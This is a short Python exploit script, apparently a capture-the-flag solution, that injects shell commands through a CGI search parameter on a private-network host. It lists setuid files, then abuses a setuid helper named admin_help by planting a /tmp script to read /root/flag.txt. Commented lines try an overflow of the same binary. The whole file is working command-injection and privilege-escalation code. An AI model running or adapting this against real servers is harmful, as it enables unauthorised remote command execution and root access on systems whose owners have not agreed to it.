#!/usr/bin/env python

import requests

url = "http://10.1.213.68/cgi-bin/search.cgi?q=;"

cmd = "find / -type f -perm -4000"
cmd = cmd.replace(' ', '+')

payload = f"{url}{cmd};"
print(payload)

res = requests.get(payload).text
print(res)

lines = res.replace('<br>', '').splitlines()
print(lines)

# for l in lines:
#     cmd = f'ls -la {l}'
#     res = requests.get(f"{url}{cmd};").text
#     print(res)

# cmd2 = "echo ' ' > /tmp/t.txt;echo 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa' |/usr/local/bin/admin_help;ls -lah /"
# cmd2 = 'cat /tmp/t.txt'

cmd2 = 'echo "cat /root/flag.txt" > /tmp/wish.sh;/usr/local/bin/admin_help'

p2 = f"{url}{cmd2};"
res2 = requests.get(p2)

print(res2.text)




